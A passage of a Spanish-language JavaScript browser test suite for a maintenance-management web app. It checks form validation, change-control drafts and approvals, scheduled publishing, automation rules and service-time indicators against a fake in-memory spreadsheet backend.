      out.usos = _cfgUsosVariable('soacha', lib.Id);
      // Reportes: el formulario vivo y sus validaciones.
      await showPanel('cronograma'); await espera(200);
      cronMostrarSubTab(clave); await espera(300);
      valor(clave + '_tecnico', 'Otras'); document.getElementById(clave + '_tecnicoOtro').value = 'Luis Técnico';
      valor(clave + '_equipo', eq); await espera(30);
      const campo = etq => document.getElementById(clave + '_' + col(etq));
      const caja = etq => document.querySelector(`#${clave}_campos [data-campo-col="${col(etq)}"]`);
      const escribir = (etq, v) => { const el = campo(etq); el.value = v; el.dispatchEvent(new Event('input', { bubbles: true })); el.dispatchEvent(new Event('change', { bubbles: true })); };
      const guardar = async () => { await guardarLecturaFormato(clave); await espera(80); return document.getElementById(clave + '_msg').textContent; };
      out.motivoOculto = caja('Motivo de la parada').hidden;
      escribir('Estado del equipo', 'No operando');
      out.motivoVisible = !caja('Motivo de la parada').hidden;
      out.faltaMotivo = await guardar();
      escribir('Motivo de la parada', 'Mantenimiento programado');
      escribir('Presión de descarga', '350'); out.limite = await guardar();
      escribir('Presión de descarga', '100.55'); out.decimales = await guardar();
      escribir('Presión de descarga', '100.5'); escribir('Presión de succión', '30');
      out.calculado = campo('Diferencia de presión').value;
      escribir('Contador de arranques', '100.5'); out.entero = await guardar();
      escribir('Contador de arranques', '100');
      out.guardada1 = await guardar();
      // Segunda lectura: el contador no puede bajar; un salto grande pregunta.
      valor(clave + '_tecnico', 'Otras'); document.getElementById(clave + '_tecnicoOtro').value = 'Luis Técnico';
      valor(clave + '_equipo', eq); await espera(30);
      escribir('Estado del equipo', 'Operando'); escribir('Motivo de la parada', '');
      escribir('Presión de descarga', '105'); escribir('Presión de succión', '31');
      escribir('Contador de arranques', '90'); out.baja = await guardar();
      escribir('Contador de arranques', '200'); preguntas.length = 0;
      out.guardada2 = await guardar(); out.preguntaSalto = preguntas.join(' ');
      out.cols = { motivo: col('Motivo de la parada'), calc: col('Diferencia de presión'), contador: col('Contador de arranques') };
      out.hoja = _cfgActivos('soacha', 'pestana')[0].Datos.hoja;
      // Lo que cambia, en el resumen de una propuesta.
      const cambiado = JSON.parse(JSON.stringify(f.Datos)); cambiado.campos.find(c => c.label === 'Presión de succión').ayuda = 'En la entrada';
      out.cambios = _cfgCambios('formato', f.Datos, cambiado, 'editar');
      return out;
    });
    const hoja = fake.hoja(id, r.hoja), enc = hoja[0] || [], c = k => enc.indexOf(k);
    check('Biblioteca de variables: una variable estándar con rango, límites, decimales y ayuda (sin cálculos), y se ve dónde se usa',
      r.sinCalculoEnBiblioteca && r.biblioteca && r.biblioteca.nombre === 'Presión de descarga [psi]' && r.biblioteca.decimales === 1
      && r.biblioteca.limites.join() === '0,300' && /manómetro/.test(r.biblioteca.ayuda) && /Presión de descarga \[psi\]/.test(r.tablaBiblioteca) && r.usos.join() === 'Compresor Atlas',
      { biblioteca: r.biblioteca, usos: r.usos });
    check('Formularios profesionales: la condición pide sus valores; arrastrar ordena; el cálculo solo ofrece números; la vista previa se prueba (condición, cálculo, ayuda, celular)',
      /marca con qué valores/.test(r.sinValoresCondicion) && r.orden[r.orden.length - 1] === 'Observaciones'
      && r.opcionesCalculo.join(' | ') === 'Presión de descarga [psi] | Presión de succión [psi] | Contador de arranques'
      && r.vpMotivoAntes === true && r.vpMotivoDespues === false && r.vpCalculo === '74.5' && r.vpAyuda && r.vpCelular,
      { condicion: r.sinValoresCondicion, orden: r.orden, opciones: r.opcionesCalculo, vp: [r.vpMotivoAntes, r.vpMotivoDespues, r.vpCalculo, r.vpAyuda, r.vpCelular] });
    check('Formularios profesionales: al publicar, la condición y el cálculo apuntan a las columnas, y la variable queda enlazada a la biblioteca',
      r.publicado && r.publicado.motivoSi.col === r.publicado.estadoCol && r.publicado.motivoSi.valores.join() === 'No operando'
      && r.publicado.formula.op === 'resta' && r.publicado.formula.a === r.publicado.descarga && r.publicado.formula.b === r.publicado.succion && r.publicado.ref && r.publicado.sinUid,
      r.publicado);
    check('Reportes: la variable con condición sale solo cuando aplica y entonces es obligatoria; límites duros y decimales no dejan guardar; el cálculo se llena solo',
      r.motivoOculto && r.motivoVisible && /Completa el campo "Motivo de la parada"/.test(r.faltaMotivo) && /no puede ser 350: va de 0 a 300/.test(r.limite)
      && /como mucho 1 decimal/.test(r.decimales) && r.calculado === '70.5' && /número entero/.test(r.entero) && /guardada/.test(r.guardada1),
      { faltaMotivo: r.faltaMotivo, limite: r.limite, decimales: r.decimales, calculado: r.calculado, entero: r.entero, guardada1: r.guardada1 });
    check('Reportes: contra la lectura anterior, el contador no puede bajar y un cambio grande pregunta; lo oculto no se guarda y el cálculo sí',
      /no puede ser menor que la lectura anterior \(100/.test(r.baja) && /guardada/.test(r.guardada2) && /Contador de arranques: 200 \(la anterior fue 100, cambió 100 %\)/.test(r.preguntaSalto)
      && hoja.length === 3 && hoja[1][c(r.cols.motivo)] === 'Mantenimiento programado' && hoja[1][c(r.cols.calc)] === '70.5'
      && (hoja[2][c(r.cols.motivo)] || '') === '' && hoja[2][c(r.cols.calc)] === '74' && hoja[2][c(r.cols.contador)] === '200',
      { baja: r.baja, guardada2: r.guardada2, pregunta: r.preguntaSalto, filas: hoja.slice(1) });
    check('Formularios profesionales: el resumen de una propuesta dice lo que cambió en las opciones avanzadas',
      r.cambios.some(x => /Presión de succión \[psi\]: ayuda: "En la entrada"/.test(x)), r.cambios);
    check('Formularios profesionales: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Control de cambios: notas de versión en Reportes, modo prueba,
    // análisis de impacto, publicación programada, borradores privados y la
    // comparación antes/después al revisar (y programar) una propuesta.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.soacha.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      let responder = true, fechaPedida = '';
      const preguntas = []; window.confirmarAccion = async o => { preguntas.push(o.texto || ''); return responder; }; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      window.pedirDatos = async () => ({ desde: fechaPedida });
      const comoAdmin = () => { usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'a', initials: 'AA' }; _aplicarRolUI(); };
      const comoEditor = () => { usuarioRol = 'editor'; currentUser = { name: 'Eddie Editor', email: 'e', initials: 'EE' }; _aplicarRolUI(); };
      googleAccessToken = 'SESS.x'; operacionAutenticada = true; comoAdmin();
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      try { localStorage.removeItem('cfgNotasVistas'); } catch (_) { /* sin almacenamiento */ }
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const marcar = (sel, si = true) => { const el = document.querySelector(sel); el.checked = si; el.dispatchEvent(new Event('change')); };
      const indice = etiqueta => _cfgEdicion.datos.campos.findIndex(c => c.label === etiqueta);
      const local = t => new Date(t - new Date(t).getTimezoneOffset() * 60000).toISOString().slice(0, 16);
      const texto = el => (el ? el.textContent.replace(/\s+/g, ' ').trim() : '');
      const out = {};
      await showPanel('configuracion'); await espera(100);
      cfgNuevaPestana(); valor('cfgPesLabel', 'Compresores'); await cfgGuardarEdicion(); await espera(50);
      const clave = _cfgClavePestana(_cfgActivos('soacha', 'pestana')[0]);
      cfgNuevoFormato(clave); valor('cfgForTitulo', 'Compresor Atlas');
      const eq = _cfgEquiposDeSede('soacha').flatMap(g => g.equipos)[0];
      marcar(`#cfgEquipos input[value="${CSS.escape(eq)}"]`);
      cfgAgregarCampo(); let n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_label`, 'Presión de descarga'); valor(`cfgC${n}_unidad`, 'psi'); valor(`cfgC${n}_min`, '90'); valor(`cfgC${n}_max`, '120');
      cfgAgregarCampo(); n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_label`, 'Contador de arranques');
      valor('cfgMotivo', 'Formato nuevo para los compresores');
      await cfgGuardarEdicion(); await espera(50);
      const fid = _cfgActivos('soacha', 'formato')[0].Id;
      const col = etq => _cfgItem('soacha', fid).Datos.campos.find(c => c.label === etq).col;
      const pes = _cfgActivos('soacha', 'pestana')[0];
      out.hojaLecturas = pes.Datos.hoja;
      await _cfgPublicar('soacha', { Id: _cfgNuevoId(), Tipo: 'alerta', Datos: { nombre: 'Descarga alta', pestana: clave, hoja: pes.Datos.hoja, col: col('Presión de descarga'),
        label: 'Presión de descarga', unidad: 'psi', tipoCampo: 'numero', condicion: 'mayor', valor: 130, equipos: [], correos: ['jefe@solucionaire.com'], horas: 12, prioridad: 'Alta' } },
        { accion: 'crear' });
      // Notas de versión en Reportes.
      await showPanel('cronograma'); await espera(200);
      const notas = document.getElementById('cfgNotasVersion');
      out.notas = { visible: !notas.hidden, texto: texto(notas) };
      cfgNotasEntendido();
      out.notasCerradas = notas.hidden;
      // Modo prueba en la vista previa: no guarda nada.
      await showPanel('configuracion'); await espera(100);
      cfgEditarFormato(fid); await espera(30);
      const vp = document.getElementById('cfgVistaPrevia');
      const vpIn = etq => [...vp.querySelectorAll('[data-campo-col]')].find(x => x.querySelector('label').textContent.startsWith(etq)).querySelector('input, select');
      const est = vpIn('Estado del equipo'); if (est) est.value = est.options ? [...est.options].map(o => o.value).find(Boolean) : '';
      vpIn('Presión de descarga').value = '150'; vpIn('Contador de arranques').value = '10';
      cfgProbarLectura();
      out.prueba = texto(document.getElementById('cfgPruebaResultado'));
      vpIn('Presión de descarga').value = 'abc'; cfgProbarLectura();
      out.pruebaMal = texto(document.getElementById('cfgPruebaResultado'));
      // Impacto: archivar la descarga avisa sus lecturas y su alerta (y se puede no seguir).
      cfgQuitarCampo(indice('Presión de descarga')); await espera(20);
      responder = false; preguntas.length = 0;
      await cfgGuardarEdicion(); await espera(30);
      out.impacto = preguntas.join(' '); out.versionTrasNo = _cfgItem('soacha', fid).Version;
      responder = true; cfgCancelarEdicion();
      // Programar: entra en vigor más tarde.
      cfgEditarFormato(fid); await espera(30);
      cfgAgregarCampo(); n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_label`, 'Temperatura'); valor(`cfgC${n}_unidad`, '°C');
      marcar('#cfgProgramar');
      document.getElementById('cfgDesde').value = local(Date.now() - 3600e3);
      await cfgGuardarEdicion(); out.pasado = texto(document.getElementById('cfgEditorMsg'));
      document.getElementById('cfgDesde').value = local(Date.now() + 2 * 3600e3);
      valor('cfgMotivo', 'Se agrega la temperatura');
      await cfgGuardarEdicion(); await espera(50);
      const it = _cfgItem('soacha', fid);
      out.programado = { hay: !!it.Programado, version: it.Version, hoyTemp: it.Datos.campos.some(c => c.label === 'Temperatura'),
        despuesTemp: !!(it.Programado && it.Programado.datos.campos.some(c => c.label === 'Temperatura')) };
      out.avisoProgramado = avisos[avisos.length - 1] || '';
      out.chip = texto(document.querySelector('#cfgFormatos .cfg-chip-programado'));
      const etiquetas = () => _formatosDePestana(_pestanaFormato(clave)).flatMap(f => f.campos.map(c => c.label));
      out.formularioHoy = etiquetas().some(l => l.startsWith('Temperatura'));
      const real = Date.now; Date.now = () => real() + 3 * 3600e3;
      await cargarConfiguracion(); await espera(30);
      out.formularioDespues = etiquetas().some(l => l.startsWith('Temperatura'));
      out.yaSinProgramado = !_cfgItem('soacha', fid).Programado;
      Date.now = real;
      await cargarConfiguracion({ forzar: true }); await espera(30);
      // Borrador privado del editor: se guarda, se sigue y se envía.
      comoEditor(); _cfgEdicion = null;
      await showPanel('configuracion'); await espera(80);
      cfgEditarFormato(fid); await espera(30);
      out.editorSinProgramar = !document.getElementById('cfgProgramar');
      out.editorVeTemp = indice('Temperatura') >= 0;
      marcar(`[data-campo="${indice('Contador de arranques')}"] .cfg-campo-pie input[type="checkbox"]`);
      await cfgGuardarBorrador(); await espera(50);
      out.msgBorrador = texto(document.getElementById('cfgEditorMsg'));
      const codigoBorrador = _cfgEdicion.borrador;
      await cfgGuardarBorrador(); await espera(30); // otra vez: el mismo borrador
      cfgCancelarEdicion();
      cfgMostrarSubTab('aprobar'); await espera(30);
      out.listaBorradores = texto(document.getElementById('cfgAprobar'));
      cfgSeguirBorrador(codigoBorrador); await espera(30);
      out.seguido = { requerido: _cfgEdicion.datos.campos[indice('Contador de arranques')].requerido, sub: _cfgSubActual, borrador: _cfgEdicion.borrador };
      valor('cfgMotivo', 'Que no se olvide el contador');
      await cfgGuardarEdicion(); await espera(50);
      out.propuesta = (_cfgPendientes('soacha')[0] || {}).Codigo;
      out.borradoresDespues = _cfgMisBorradores('soacha').length;
      // El admin: no ve borradores ajenos; ve el impacto y compara antes y después; aprueba programado.
      comoAdmin(); cfgMostrarSubTab('aprobar'); await espera(30);
      const aprobar = document.getElementById('cfgAprobar');
      out.adminNoVeBorradores = !/Mis borradores/.test(aprobar.textContent);
      out.impactoPropuesta = texto(aprobar.querySelector('.cfg-impacto'));
      cfgVerPropuesta(out.propuesta); await espera(30);
      out.comparar = [...aprobar.querySelectorAll('.cfg-comparar-titulo')].map(x => x.textContent);
      out.vistas = [texto(document.getElementById('cfgVistaAntes')), texto(document.getElementById('cfgVistaPropuesta'))];
      fechaPedida = local(Date.now() + 5 * 3600e3);
      await cfgAprobarProgramado(out.propuesta); await espera(50);
      const prop = _cfgDe('soacha').propuestas.find(x => x.Codigo === out.propuesta);
      out.aprobada = { estado: prop.EstadoPropuesta, nota: prop.Nota };
      const it2 = _cfgItem('soacha', fid);
      out.reprogramado = { minutos: it2.Programado ? Math.round((Date.parse(it2.Programado.desde) - Date.parse(fechaPedida)) / 60000) : null,
        requerido: !!(it2.Programado && it2.Programado.datos.campos.find(c => c.label === 'Contador de arranques').requerido), hoySinTemp: !it2.Datos.campos.some(c => c.label === 'Temperatura') };
      // Impacto en una lista: un tipo de orden que se archiva y que ya usan órdenes.
      const ordenesAntes = allOrdenes;
      allOrdenes = [{ TipoMantenimiento: 'Lubricación' }, { TipoMantenimiento: 'Lubricación' }, { TipoMantenimiento: 'Preventivo' }];
      const lista = { lista: 'tiposOrden', valores: ['Lubricación', 'Inspección'], archivados: [] };
      out.impactoLista = _cfgImpacto('soacha', { Tipo: 'lista', Datos: { lista: 'tiposOrden', valores: ['Inspección'], archivados: ['Lubricación'] } }, lista);
      out.impactoListaSinUso = _cfgImpacto('soacha', { Tipo: 'lista', Datos: { lista: 'tiposOrden', valores: ['Lubricación'], archivados: ['Inspección'] } }, lista);
      allOrdenes = ordenesAntes;
      return out;
    });
    const pub = fake.hoja(id, 'CfgPublicada'), encP = pub[0] || [];
    const filaF = pub.find(f => f[encP.indexOf('Tipo')] === 'formato') || [];
    const hist = fake.hoja(id, 'CfgHistorial'), encH = hist[0] || [];
    const props = fake.hoja(id, 'CfgPropuestas'), encR = props[0] || [];
    const borradores = props.filter(f => /^BR-/.test(f[encR.indexOf('Codigo')]));
    check('Notas de versión: Reportes dice qué cambió en los formularios (con el motivo) hasta que se marca "Entendido"',
      r.notas.visible && /Compresor Atlas/.test(r.notas.texto) && /Formato nuevo para los compresores/.test(r.notas.texto) && !/Descarga alta/.test(r.notas.texto) && r.notasCerradas,
      { notas: r.notas, cerradas: r.notasCerradas });
    check('Modo prueba: lo escrito en la vista previa pasa por las revisiones de una lectura (rango, alertas, errores) sin guardar nada',
      /Se guardaría/.test(r.prueba) && /Presión de descarga \[psi\] = 150 está fuera de lo normal/.test(r.prueba) && /Avisaría por correo: Descarga alta/.test(r.prueba)
      && /No se guardaría: .*Presión de descarga/.test(r.pruebaMal) && fake.hoja(id, r.hojaLecturas).length <= 1,
      { prueba: r.prueba, mal: r.pruebaMal });
    check('Análisis de impacto: antes de publicar dice que la variable deja de pedirse y que su alerta deja de avisar; si no se sigue, no se publica',
      /"Presión de descarga \[psi\]" deja de pedirse/.test(r.impacto) && /La alerta "Descarga alta" usa una variable que sale/.test(r.impacto) && r.versionTrasNo === 1,
      { impacto: r.impacto, version: r.versionTrasNo });
    check('Publicación programada: rige lo de ahora hasta la hora (chip "Cambia el…") y después lo nuevo, sin volver a abrir la app; la hoja guarda las dos versiones',
      /más adelante/.test(r.pasado) && r.programado.hay && r.programado.version === 2 && !r.programado.hoyTemp && r.programado.despuesTemp && /entra en vigor el/.test(r.avisoProgramado)
      && /^Cambia el/.test(r.chip) && !r.formularioHoy && r.formularioDespues && r.yaSinProgramado
      && !/Temperatura/.test(filaF[encP.indexOf('Datos')]) && /Temperatura/.test(filaF[encP.indexOf('DatosProximos')]) && !!filaF[encP.indexOf('Desde')]
      && hist.slice(1).some(f => f[encH.indexOf('Motivo')] === 'Se agrega la temperatura' && f[encH.indexOf('Desde')]),
      { pasado: r.pasado, programado: r.programado, aviso: r.avisoProgramado, chip: r.chip, hoy: r.formularioHoy, despues: r.formularioDespues });
    check('Borradores: el editor guarda a medias (no puede programar), lo sigue desde "Mis propuestas" y al enviarlo queda "Usado"; el admin no ve borradores ajenos',
      r.editorSinProgramar && r.editorVeTemp && /Borrador BR-0001(-\w+)? guardado/.test(r.msgBorrador) && /Mis borradores \(1\)/.test(r.listaBorradores) && /Compresor Atlas/.test(r.listaBorradores)
      && r.seguido.requerido === true && r.seguido.sub === 'formatos' && /^BR-0001/.test(r.seguido.borrador) && /^PR-/.test(r.propuesta || '') && r.borradoresDespues === 0
      && borradores.length === 1 && borradores[0][encR.indexOf('Estado')] === 'Usado' && r.adminNoVeBorradores,
      { msg: r.msgBorrador, lista: r.listaBorradores, seguido: r.seguido, propuesta: r.propuesta, despues: r.borradoresDespues, filas: borradores.map(f => f[encR.indexOf('Estado')]) });
    check('Revisión: la propuesta dice lo que toca, compara antes y después, y se aprueba programada (rige lo de ahora hasta esa hora)',
      /"Contador de arranques" pasa a ser obligatoria/.test(r.impactoPropuesta) && r.comparar.join() === 'Antes,Con el cambio'
      && r.vistas.every(v => /Contador de arranques/.test(v)) && r.aprobada.estado === 'Aprobada' && /Programada para el/.test(r.aprobada.nota)
      && r.reprogramado.minutos === 0 && r.reprogramado.requerido && r.reprogramado.hoySinTemp,
      { impacto: r.impactoPropuesta, comparar: r.comparar, aprobada: r.aprobada, reprogramado: r.reprogramado });
    check('Impacto en las listas: archivar un tipo de orden que usan órdenes dice cuántas (y uno sin usar no pregunta)',
      r.impactoLista.length === 1 && /2 órdenes tienen el tipo Lubricación: no cambian, pero deja de ofrecerse para las nuevas/.test(r.impactoLista[0]) && !r.impactoListaSinUso.length,
      { impacto: r.impactoLista, sinUso: r.impactoListaSinUso });
    check('Control de cambios: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Automatización sin código: reglas sobre las lecturas (valor y "cada N"
    // del contador) que proponen una orden ya llena o le dicen algo al
    // técnico, sin repetir la orden abierta; tiempos de atención por
    // prioridad; requisitos para cerrar una orden.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      const preguntas = []; window.confirmarAccion = async o => { preguntas.push((o.titulo || '') + ' | ' + (o.texto || '')); return true; };
      const alertas = []; window.alert = m => alertas.push(String(m));
      const avisos = []; window.aviso = m => avisos.push(m);
      googleAccessToken = 'SESS.x'; operacionAutenticada = true; usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'a', initials: 'AA' }; _aplicarRolUI();
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const marcar = (sel, si = true) => { const el = document.querySelector(sel); el.checked = si; el.dispatchEvent(new Event('change')); };
      const texto = el => (el ? el.textContent.replace(/\s+/g, ' ').trim() : '');
      const out = {};
      await showPanel('configuracion'); await espera(100);
      cfgNuevaPestana(); valor('cfgPesLabel', 'Compresores'); await cfgGuardarEdicion(); await espera(50);
      const clave = _cfgClavePestana(_cfgActivos('soacha', 'pestana')[0]);
      cfgNuevoFormato(clave); valor('cfgForTitulo', 'Compresor Atlas');
      const eq = _cfgEquiposDeSede('soacha').flatMap(g => g.equipos)[0];
      marcar(`#cfgEquipos input[value="${CSS.escape(eq)}"]`);
      cfgAgregarCampo(); let n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_label`, 'Horas de marcha'); valor(`cfgC${n}_unidad`, 'h');
      cfgAgregarCampo(); n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_tipo`, 'lista'); valor(`cfgC${n}_label`, 'Nivel de aceite'); valor(`cfgC${n}_opciones`, 'Alto, Normal, Bajo');
      await cfgGuardarEdicion(); await espera(50);
      const fmt = _cfgActivos('soacha', 'formato')[0];
      const col = etq => fmt.Datos.campos.find(c => c.label === etq).col;
      const plantillaId = _cfgNuevoId();
      await _cfgPublicar('soacha', { Id: plantillaId, Tipo: 'plantilla', Datos: { nombre: 'Cambio de aceite', descripcion: 'Cambio de aceite del compresor', tipo: 'Preventivo',
        prioridad: 'Media', observaciones: 'Usar aceite sintético', tareas: ['Drenar el aceite', 'Cambiar el filtro'], equipos: [] } }, { accion: 'crear' });
      // Regla "cada 2000 h" con plantilla.
      cfgMostrarSubTab('automatizacion'); await espera(30);
      cfgNuevaRegla(); valor('cfgAlePestana', clave); valor('cfgRegNombre', 'Cambio de aceite cada 2000 h');
      await cfgGuardarEdicion(); out.sinVariable = texto(document.getElementById('cfgEditorMsg'));
      valor('cfgAleVariable', col('Horas de marcha')); valor('cfgAleCondicion', 'cada');
      out.condiciones = [...document.getElementById('cfgAleCondicion').options].map(o => o.textContent);
      valor('cfgRegCada', '2000'); valor('cfgRegPlantilla', plantillaId);
      await cfgGuardarEdicion(); await espera(50);
      // Regla de lista que solo le dice algo al técnico.
      cfgNuevaRegla(); valor('cfgAlePestana', clave); valor('cfgRegNombre', 'Aceite bajo');
      valor('cfgAleVariable', col('Nivel de aceite'));
      marcar('#cfgAutomatizacion fieldset input[value="Bajo"]'); marcar('#cfgRegOrden', false);
      await cfgGuardarEdicion(); out.sinAccion = texto(document.getElementById('cfgEditorMsg'));
      valor('cfgRegMensaje', 'Completa el aceite antes de arrancar');
      await cfgGuardarEdicion(); await espera(50);
      // Tiempos de atención y requisitos para cerrar.
      cfgEditarSla(); valor('cfgSlaBaja', ''); await cfgGuardarEdicion(); await espera(50);
      cfgEditarCierre(); await cfgGuardarEdicion(); await espera(50);
      out.panel = texto(document.getElementById('cfgAutomatizacion'));
      out.reglas = _cfgActivos('soacha', 'regla').map(x => ({ nombre: x.Datos.nombre, condicion: x.Datos.condicion, cada: x.Datos.cada, plantilla: x.Datos.plantilla === plantillaId, orden: x.Datos.orden }));
      out.sla = (_cfgActivos('soacha', 'sla')[0] || {}).Datos;
      // Reportes: tres lecturas del mismo equipo.
      await showPanel('cronograma'); await espera(200);
      cronMostrarSubTab(clave); await espera(300);
      const lectura = async (horas, nivel) => {
        valor(clave + '_tecnico', 'Otras'); document.getElementById(clave + '_tecnicoOtro').value = 'Luis Técnico';
        valor(clave + '_equipo', eq); await espera(30);
        const est = document.getElementById(clave + '_' + col('Estado del equipo'));
        est.value = [...est.options].map(o => o.value).find(Boolean); est.dispatchEvent(new Event('change', { bubbles: true }));
        const h = document.getElementById(clave + '_' + col('Horas de marcha')); h.value = horas; h.dispatchEvent(new Event('input', { bubbles: true }));
        const a = document.getElementById(clave + '_' + col('Nivel de aceite')); a.value = nivel; a.dispatchEvent(new Event('change', { bubbles: true }));
        preguntas.length = 0;
        await guardarLecturaFormato(clave); await espera(120);
        return { msg: texto(document.getElementById(clave + '_msg')), preguntas: preguntas.slice() };
      };
      out.l1 = await lectura('1990', 'Normal');
      avisos.length = 0;
      out.l2 = await lectura('2010', 'Bajo');
      out.avisosL2 = avisos.slice();
      out.orden = { panel: document.querySelector('.panel.active')?.id, descripcion: document.getElementById('f_descripcion').value, tipo: document.getElementById('f_tipo').value,
        equipo: document.getElementById('f_equipo').value, obs: document.getElementById('f_observaciones').value,
        tareas: [...document.querySelectorAll('#tbody_tareas tr')].map(tr => tr.querySelector('input[type="text"]').value) };
      // Ya hay una orden abierta de esa regla: no se propone otra.
      allOrdenes.push({ id: 'OT-0901', NumeroOrden: 'OT-0901', Estado: 'Pendiente', Equipo: eq, Prioridad: 'Media', Title: 'Cambio de aceite', Observaciones: out.orden.obs, FechaCreacion: new Date().toISOString() });
      await showPanel('cronograma'); await espera(150); cronMostrarSubTab(clave); await espera(200);
      out.l3 = await lectura('4010', 'Normal');
      // Tiempos de atención en Pendientes.
      const hace = h => new Date(Date.now() - h * 3600e3).toISOString();
      await showPanel('pendientes'); await espera(300);
      allOrdenes = [
        { id: 'OT-1', NumeroOrden: 'OT-1', Estado: 'Pendiente', Prioridad: 'Urgente', Title: 'Fuga', Equipo: eq, TipoMantenimiento: 'Correctivo', FechaCreacion: hace(6) },
        { id: 'OT-2', NumeroOrden: 'OT-2', Estado: 'Aprobada', Prioridad: 'Alta', Title: 'Ruido', Equipo: eq, TipoMantenimiento: 'Correctivo', FechaCreacion: hace(2),
          tareas: [{ descripcion: 'Revisar rodamientos', ok: false }, { descripcion: 'Ajustar correas', ok: false }] },
        { id: 'OT-3', NumeroOrden: 'OT-3', Estado: 'Pendiente', Prioridad: 'Baja', Title: 'Pintura', Equipo: eq, TipoMantenimiento: 'Mejora', FechaCreacion: hace(500) },
        { id: 'OT-4', NumeroOrden: 'OT-4', Estado: 'Cerrada', Prioridad: 'Urgente', Title: 'Vieja', Equipo: eq, TipoMantenimiento: 'Correctivo', FechaCreacion: hace(900) },
      ];
      renderPendientes(); await espera(100);
      const tarjeta = id => texto(document.getElementById('pend-' + id));
      out.slaChips = { ot1: tarjeta('OT-1'), ot2: tarjeta('OT-2'), ot3: tarjeta('OT-3') };
      out.slaResumen = { visible: !document.getElementById('pendSla').hidden, texto: texto(document.getElementById('pendSla')) };
      // Requisitos para cerrar: el atajo no deja; el cierre completo dice qué falta.
      await marcarRealizada('OT-2'); out.atajo = alertas.slice(-1)[0] || '';
      out.ot2Estado = allOrdenes.find(o => o.id === 'OT-2').Estado;
      abrirModalCompletar('OT-2'); await espera(400);
      document.getElementById('mFechaEjecucion').value = new Date().toISOString().slice(0, 10);
      document.getElementById('mEjecutadoPor').value = 'Luis Técnico';
      document.getElementById('mObsCierre').value = 'Se cambiaron los rodamientos';
      await guardarCierre(); await espera(100);
      out.cierre = texto(document.getElementById('alertEditor'));
      out.ot2EstadoTrasCierre = allOrdenes.find(o => o.id === 'OT-2').Estado;
      out.faltaNada = _autoFaltaParaCerrar({ TipoMantenimiento: 'Correctivo' }, { firma: 'data:x', horas: '', tiempo: '', tareasHechas: 2, tareasTotal: 2 });
      out.cambiosRegla = _cfgCambios('regla', null, _cfgActivos('soacha', 'regla')[0].Datos, 'crear');
      return out;
    });
    check('Automatización: la regla pide su variable y una acción; con un número ofrece "Cada (contador u horómetro)"; los tiempos y requisitos se guardan',
      /Elige la variable/.test(r.sinVariable) && /proponer una orden o decirle algo/.test(r.sinAccion) && r.condiciones.includes('Cada (contador u horómetro)')
      && r.reglas.length === 2 && r.reglas.some(x => x.condicion === 'cada' && x.cada === 2000 && x.plantilla && x.orden) && r.reglas.some(x => x.condicion === 'igual' && !x.orden)
      && r.sla && r.sla.horas.Urgente === 4 && r.sla.horas.Alta === 24 && r.sla.horas.Baja === null
      && /Cambio de aceite cada 2000 h/.test(r.panel) && /Cada 2000 h/.test(r.panel) && /plantilla "Cambio de aceite"/.test(r.panel) && /Urgente: 4 h/.test(r.panel)
      && /Firma del técnico que la ejecuta, todas las tareas marcadas como hechas/.test(r.panel) && /Regla nueva/.test(r.cambiosRegla[0] || ''),
      { sinVariable: r.sinVariable, sinAccion: r.sinAccion, reglas: r.reglas, sla: r.sla, panel: r.panel.slice(0, 600) });
    check('Reglas en Reportes: "cada 2000 h" no se cumple sin lectura anterior; al pasar las 2000 h propone la orden y la abre llena con la plantilla; el mensaje sale al técnico',
      r.l1.preguntas.length === 0 && /guardada/.test(r.l1.msg)
      && r.l2.preguntas.length === 1 && /Regla "Cambio de aceite cada 2000 h"/.test(r.l2.preguntas[0]) && /Horas de marcha llegó a 2010 h en /.test(r.l2.preguntas[0])
      && r.avisosL2.some(a => /Aceite bajo: Completa el aceite antes de arrancar/.test(a))
      && r.orden.panel === 'panel-nueva' && r.orden.descripcion === 'Cambio de aceite del compresor' && r.orden.tipo === 'Preventivo' && r.orden.equipo
      && /Usar aceite sintético/.test(r.orden.obs) && /Regla "Cambio de aceite cada 2000 h": Horas de marcha llegó a 2010 h en la lectura /.test(r.orden.obs)
      && r.orden.tareas.join(' | ') === 'Drenar el aceite | Cambiar el filtro',
      { l1: r.l1, l2: r.l2, avisos: r.avisosL2, orden: r.orden });
    check('Reglas: si ya hay una orden abierta de la regla para el equipo, no se propone otra',
      r.l3.preguntas.length === 0 && /ya está abierta la orden OT-0901/.test(r.l3.msg), r.l3);
    check('Tiempos de atención: las órdenes abiertas dicen cuánto les falta o desde cuándo están fuera de tiempo, y Pendientes cuenta las vencidas',
      /Fuera de tiempo hace 2 h/.test(r.slaChips.ot1) && /Vence en 22 h/.test(r.slaChips.ot2) && !/Vence|Fuera de tiempo/.test(r.slaChips.ot3)
      && r.slaResumen.visible && /^1 orden está fuera del tiempo de atención/.test(r.slaResumen.texto), { chips: r.slaChips, resumen: r.slaResumen });
    check('Requisitos para cerrar: el atajo "realizada" no cierra y dice qué se exige; el cierre completo dice qué falta (firma, tareas) y no cierra',
